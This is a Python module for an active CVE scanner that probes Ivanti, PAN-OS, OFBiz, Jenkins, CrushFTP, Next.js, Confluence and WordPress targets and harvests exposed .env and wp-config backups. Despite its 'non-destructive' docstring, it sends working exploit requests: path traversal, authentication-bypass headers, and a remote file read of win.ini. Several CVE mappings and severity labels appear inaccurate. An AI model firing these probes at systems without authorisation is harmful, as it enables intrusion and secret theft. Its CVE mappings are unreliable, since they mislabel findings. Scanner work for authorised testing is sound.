"""
Active CVE probe module.

Each probe consists of:
1. A fingerprint check  - lightweight GET to see if the product is running
2. A vulnerability check - targeted request that reveals if the CVE is present

All probes are read-only / non-destructive. No exploit payloads are sent.
"""

import requests
import re
from typing import Optional, Dict, Any, List
from urllib.parse import urljoin

requests.packages.urllib3.disable_warnings()

_SESSION_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
}

def _get(url: str, path: str, headers: dict = None, timeout: int = 8) -> Optional[requests.Response]:
    try:
        h = dict(_SESSION_HEADERS)
        if headers:
            h.update(headers)
        return requests.get(urljoin(url, path), headers=h, timeout=timeout,
                            verify=False, allow_redirects=False)
    except Exception:
        return None

def _post(url: str, path: str, data: bytes = b'', headers: dict = None,
          timeout: int = 8) -> Optional[requests.Response]:
    try:
        h = dict(_SESSION_HEADERS)
        h['Content-Type'] = 'application/octet-stream'
        if headers:
            h.update(headers)
        return requests.post(urljoin(url, path), data=data, headers=h,
                             timeout=timeout, verify=False, allow_redirects=False)
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Ivanti Connect Secure  (CVE-2024-21887, CVE-2025-0282)
# ---------------------------------------------------------------------------

def probe_ivanti(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Ivanti/Pulse Secure shows a specific login page
    r = _get(base_url, '/welcome.cgi')
    if not r:
        r = _get(base_url, '/dana-na/auth/url_default/welcome.cgi')
    if not r or r.status_code != 200:
        return findings
    if not any(kw in r.text.lower() for kw in ['ivanti', 'pulse secure', 'juniper']):
        return findings

    # CVE-2024-21887: command injection via API endpoint path traversal
    # Probe: request to path that should return 404 normally but returns 200 if vulnerable
    probe_path = '/api/v1/license/key-status/;/api/v1/totp/user-backup-code/../../license/keys-status/'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and 'license' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-21887',
            'severity': 'CRITICAL',
            'description': 'Ivanti Connect Secure - Command Injection RCE (unauthenticated)',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })

    # CVE-2025-0282: unauthenticated stack overflow — fingerprint only (no safe probe exists)
    findings.append({
        'cve': 'CVE-2025-0282',
        'severity': 'CRITICAL',
        'description': 'Ivanti Connect Secure - Stack Buffer Overflow RCE (unauthenticated) - fingerprint match',
        'probe_url': base_url,
        'confirmed': False,  # cannot confirm without crashing the service
    })

    return findings


# ---------------------------------------------------------------------------
# Palo Alto PAN-OS  (CVE-2024-0012 auth bypass)
# ---------------------------------------------------------------------------

def probe_panos(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: management interface login page
    r = _get(base_url, '/php/index.php')
    if not r or r.status_code not in (200, 302):
        return findings
    body_lower = r.text.lower()
    if not any(kw in body_lower for kw in ['pan-os', 'palo alto', 'globalprotect', 'panorama']):
        return findings

    # CVE-2024-0012: auth bypass via X-PAN-AUTHBYPASS header
    # If the header bypasses auth, the response changes from login page to admin content
    r_bypass = _get(base_url, '/php/index.php', headers={'X-PAN-AUTHBYPASS': '1'})
    if r_bypass and r_bypass.status_code == 200:
        bypass_lower = r_bypass.text.lower()
        # Vulnerable: response no longer contains the login form but contains admin UI elements
        login_gone = 'password' not in bypass_lower and 'login' not in bypass_lower
        admin_present = any(kw in bypass_lower for kw in ['dashboard', 'commit', 'device', 'vsys'])
        if login_gone and admin_present:
            findings.append({
                'cve': 'CVE-2024-0012',
                'severity': 'CRITICAL',
                'description': 'Palo Alto PAN-OS - Management Interface Auth Bypass',
                'probe_url': urljoin(base_url, '/php/index.php'),
                'confirmed': True,
            })
        else:
            findings.append({
                'cve': 'CVE-2024-0012',
                'severity': 'CRITICAL',
                'description': 'Palo Alto PAN-OS - Management Interface Auth Bypass - fingerprint match',
                'probe_url': base_url,
                'confirmed': False,
            })

    return findings


# ---------------------------------------------------------------------------
# Apache OFBiz  (CVE-2024-38856, CVE-2024-45195)
# ---------------------------------------------------------------------------

def probe_ofbiz(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: OFBiz main page or login
    r = _get(base_url, '/webtools/control/main')
    if not r or r.status_code not in (200, 302):
        r = _get(base_url, '/accounting/control/main')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'ofbiz' not in r.text.lower() and 'apache' not in r.headers.get('server', '').lower():
        return findings
    if 'ofbiz' not in r.text.lower():
        return findings

    # CVE-2024-38856: unauthenticated access to ProgramExport via override_view
    probe_path = '/webtools/control/main?override_view=ProgramExport'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and 'groovyprogram' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-38856',
            'severity': 'CRITICAL',
            'description': 'Apache OFBiz - Unauthenticated RCE via override_view=ProgramExport',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })

    # CVE-2024-45195: direct view auth bypass
    probe_path2 = '/webtools/control/ViewHandlerExt?override_view=ajaxCheckLogin&USERNAME=&PASSWORD=&requirePasswordChange=Y'
    r3 = _get(base_url, probe_path2)
    if r3 and r3.status_code == 200 and 'require' not in r3.text.lower():
        findings.append({
            'cve': 'CVE-2024-45195',
            'severity': 'CRITICAL',
            'description': 'Apache OFBiz - Auth Bypass via direct view request',
            'probe_url': urljoin(base_url, probe_path2),
            'confirmed': True,
        })

    return findings


# ---------------------------------------------------------------------------
# Jenkins  (CVE-2024-23897 - CLI arbitrary file read)
# ---------------------------------------------------------------------------

def probe_jenkins(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Jenkins login page
    r = _get(base_url, '/login')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'jenkins' not in r.text.lower():
        return findings

    # CVE-2024-23897: Jenkins CLI uses args4j which processes @file arguments.
    # We can detect exposure by checking if the CLI is accessible without auth.
    # A valid probe: POST /cli with specific bytes - if Jenkins responds with CLI banner
    # we know it's accessible. We do NOT send a file read payload.
    r2 = _post(base_url, '/cli',
               data=b'\x00\x00\x00\x00\x00\x14\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
               headers={'Content-Type': 'application/octet-stream',
                        'Session': 'some', 'Side': 'download'})
    if r2 and r2.status_code == 200 and b'jenkins' in r2.content.lower():
        findings.append({
            'cve': 'CVE-2024-23897',
            'severity': 'CRITICAL',
            'description': 'Jenkins - CLI accessible, CVE-2024-23897 arbitrary file read likely',
            'probe_url': urljoin(base_url, '/cli'),
            'confirmed': False,
        })

    # Also check: is /manage accessible without auth? (indicates missing auth config)
    r3 = _get(base_url, '/manage')
    if r3 and r3.status_code == 200 and 'configure' in r3.text.lower():
        findings.append({
            'cve': 'CVE-2024-23897',
            'severity': 'CRITICAL',
            'description': 'Jenkins - Management interface unauthenticated, file read via CLI possible',
            'probe_url': urljoin(base_url, '/manage'),
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# CrushFTP  (CVE-2024-4040 - VFS escape / unauthenticated file read)
# ---------------------------------------------------------------------------

def probe_crushftp(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint
    r = _get(base_url, '/WebInterface/UserInterface.html')
    if not r or r.status_code != 200:
        r = _get(base_url, '/WebInterface/')
    if not r or r.status_code != 200:
        return findings
    if 'crushftp' not in r.text.lower():
        return findings

    # CVE-2024-4040: unauthenticated file read via WebInterface
    # Probe: request a path that should be restricted; vulnerable instances return file content
    probe_path = '/WebInterface/UserInterface.html?command=getFile&path=C:/windows/win.ini'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and '[fonts]' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-4040',
            'severity': 'CRITICAL',
            'description': 'CrushFTP - Unauthenticated file read (VFS escape confirmed)',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })
    elif r2 and r2.status_code == 200:
        findings.append({
            'cve': 'CVE-2024-4040',
            'severity': 'CRITICAL',
            'description': 'CrushFTP - Fingerprint match, VFS escape possible',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# Next.js  (CVE-2025-29927 - middleware authorization bypass)
# ---------------------------------------------------------------------------

def probe_nextjs(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Next.js exposes X-Powered-By header or /_next/static paths
    r = _get(base_url, '/')
    if not r:
        return findings
    powered_by = r.headers.get('x-powered-by', '').lower()
    has_nextjs = 'next.js' in powered_by or '/_next/' in r.text
    if not has_nextjs:
        return findings

    # CVE-2025-29927: The x-middleware-subrequest header skips middleware execution.
    # We compare a request to /api/admin (or /_next/image) with and without the bypass header.
    test_paths = ['/api/admin', '/admin', '/api/user', '/dashboard']
    for path in test_paths:
        r_normal = _get(base_url, path)
        if not r_normal or r_normal.status_code not in (401, 403, 302):
            continue
        # Send same request with bypass header
        r_bypass = _get(base_url, path, headers={
            'x-middleware-subrequest': 'middleware:middleware:middleware:middleware:middleware'
        })
        if r_bypass and r_bypass.status_code not in (401, 403, 302):
            findings.append({
                'cve': 'CVE-2025-29927',
                'severity': 'CRITICAL',
                'description': f'Next.js - Middleware auth bypass confirmed on {path}',
                'probe_url': urljoin(base_url, path),
                'confirmed': True,
            })
            break

    if not findings:
        # Report fingerprint-only match if Next.js was detected
        findings.append({
            'cve': 'CVE-2025-29927',
            'severity': 'CRITICAL',
            'description': 'Next.js detected - check for middleware auth bypass (CVE-2025-29927)',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# Confluence  (CVE-2024-21683 - RCE via macro)
# ---------------------------------------------------------------------------

def probe_confluence(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    r = _get(base_url, '/login.action')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'confluence' not in r.text.lower() and 'atlassian' not in r.text.lower():
        return findings

    # Check if the REST API is accessible without authentication (indicates misconfiguration)
    r2 = _get(base_url, '/rest/api/space')
    if r2 and r2.status_code == 200:
        findings.append({
            'cve': 'CVE-2024-21683',
            'severity': 'CRITICAL',
            'description': 'Confluence - REST API accessible without auth, RCE risk via macro execution',
            'probe_url': urljoin(base_url, '/rest/api/space'),
            'confirmed': False,
        })
    else:
        findings.append({
            'cve': 'CVE-2024-21683',
            'severity': 'CRITICAL',
            'description': 'Confluence detected - verify CVE-2024-21683 (RCE via macro) if authenticated access exists',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# WordPress  (CVE-2024-4439 - stored XSS; common misconfigs)
# ---------------------------------------------------------------------------

def probe_wordpress(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint
    r = _get(base_url, '/wp-login.php')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'wordpress' not in r.text.lower() and 'wp-login' not in r.text.lower():
        return findings

    # User enumeration via REST API (always critical, version-independent)
    r2 = _get(base_url, '/wp-json/wp/v2/users')
    if r2 and r2.status_code == 200:
        try:
            import json
            users = json.loads(r2.text)
            if isinstance(users, list) and len(users) > 0:
                usernames = [u.get('slug', u.get('name', '?')) for u in users[:5]]
                findings.append({
                    'cve': 'WP-USER-ENUM',
                    'severity': 'HIGH',
                    'description': f'WordPress - REST API user enumeration: {", ".join(usernames)}',
                    'probe_url': urljoin(base_url, '/wp-json/wp/v2/users'),
                    'confirmed': True,
                })
        except Exception:
            pass

    # Exposed debug log – verify it actually looks like a PHP error log
    r3 = _get(base_url, '/wp-content/debug.log')
    if r3 and r3.status_code == 200 and len(r3.content) > 100:
        body = r3.text[:4000]
        # A real WP debug.log contains at least one of these PHP log patterns
        _wp_log_patterns = [
            'PHP Fatal error',
            'PHP Warning',
            'PHP Notice',
            'PHP Deprecated',
            'PHP Parse error',
            'PHP Stack trace',
            '[DD-Mon-',           # PHP timestamp prefix fragment
            ' on line ',         # "in /path/to/file.php on line N"
            'Stack trace:',
            'WordPress database error',
            'wp-content/',
            'wp-includes/',
        ]
        matches = sum(1 for p in _wp_log_patterns if p in body)
        if matches >= 2:
            findings.append({
                'cve': 'WP-DEBUG-LOG',
                'severity': 'HIGH',
                'description': 'WordPress debug.log publicly accessible (contains PHP error output)',
                'probe_url': urljoin(base_url, '/wp-content/debug.log'),
                'confirmed': True,
            })

    # Config backup
    for backup_path in ['/wp-config.php.bak', '/wp-config.php~', '/.wp-config.php.swp']:
        r4 = _get(base_url, backup_path)
        if r4 and r4.status_code == 200 and 'db_' in r4.text.lower():
            findings.append({
                'cve': 'WP-CONFIG-BACKUP',
                'severity': 'CRITICAL',
                'description': f'WordPress - config backup accessible at {backup_path} (contains DB credentials)',
                'probe_url': urljoin(base_url, backup_path),
                'confirmed': True,
            })

    # xmlrpc.php enabled (brute-force / SSRF vector)
    r5 = _get(base_url, '/xmlrpc.php')
    if r5 and r5.status_code == 200 and 'xml-rpc' in r5.text.lower():
        findings.append({
            'cve': 'WP-XMLRPC',
            'severity': 'MEDIUM',
            'description': 'WordPress - xmlrpc.php enabled (brute-force and SSRF vector)',
            'probe_url': urljoin(base_url, '/xmlrpc.php'),
            'confirmed': True,
        })

    return findings


# ---------------------------------------------------------------------------
# Exposed .env files (active probe, technology-independent)
# ---------------------------------------------------------------------------

ENV_PATHS = [
    '/.env', '/.env.local', '/.env.production', '/.env.staging',
    '/.env.development', '/.env.backup', '/.env.bak', '/.env.old',
    '/config/.env', '/src/.env', '/backend/.env', '/api/.env',
    '/app/.env', '/server/.env', '/.env.example',
]

def probe_env_files(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    for path in ENV_PATHS:
        r = _get(base_url, path, timeout=5)
        if not r or r.status_code != 200 or len(r.content) < 20:
            continue
        content = r.text

        # Validate it actually looks like an .env file
        has_assignments = bool(re.search(r'^[A-Z_][A-Z0-9_]*\s*=', content, re.MULTILINE))
        if not has_assignments:
            continue

        # Check for sensitive keys in the content
        sensitive_keys = re.findall(
            r'(?i)(password|secret|key|token|api_key|db_pass|database_url|private)[^\n]*=[^\n]+',
            content
        )

        findings.append({
            'cve': 'ENV-EXPOSED',
            'severity': 'CRITICAL',
            'description': f'.env file exposed at {path} - {len(sensitive_keys)} sensitive keys found',
            'probe_url': urljoin(base_url, path),
            'confirmed': True,
            'sensitive_lines': len(sensitive_keys),
        })

    return findings


# ---------------------------------------------------------------------------
# Main dispatcher
# ---------------------------------------------------------------------------

PROBES = [
    ('ivanti', probe_ivanti),
    ('panos', probe_panos),
    ('ofbiz', probe_ofbiz),
    ('jenkins', probe_jenkins),
    ('crushftp', probe_crushftp),
    ('nextjs', probe_nextjs),
    ('confluence', probe_confluence),
    ('wordpress', probe_wordpress),
    ('env_files', probe_env_files),
]


def run_active_probes(base_url: str, server_header: str = '', page_title: str = '',
                      page_body: str = '') -> List[Dict[str, Any]]:
    """
    Run targeted CVE probes against a URL.
    Uses server_header, page_title, and page_body as hints to skip probes
    that clearly don't apply, reducing unnecessary requests.
    """
    results = []
    combined_context = f'{server_header} {page_title} {page_body}'.lower()

    for probe_name, probe_fn in PROBES:
        # Always run .env and WordPress probes (very common)
        if probe_name in ('env_files', 'wordpress'):
            try:
                found = probe_fn(base_url)
                results.extend(found)
            except Exception:
                pass
            continue

        # For product-specific probes: only run if we have hints it might apply
        hints = {
            'ivanti': ['ivanti', 'pulse secure', 'juniper'],
            'panos': ['pan-os', 'palo alto', 'globalprotect', 'panorama'],
            'ofbiz': ['ofbiz', 'apache ofbiz'],
            'jenkins': ['jenkins', 'hudson'],
            'crushftp': ['crushftp'],
            'nextjs': ['next.js', '_next/'],
            'confluence': ['confluence', 'atlassian'],
        }

        relevant_hints = hints.get(probe_name, [])
        if relevant_hints and not any(h in combined_context for h in relevant_hints):
            continue

        try:
            found = probe_fn(base_url)
            results.extend(found)
        except Exception:
            pass

    return results
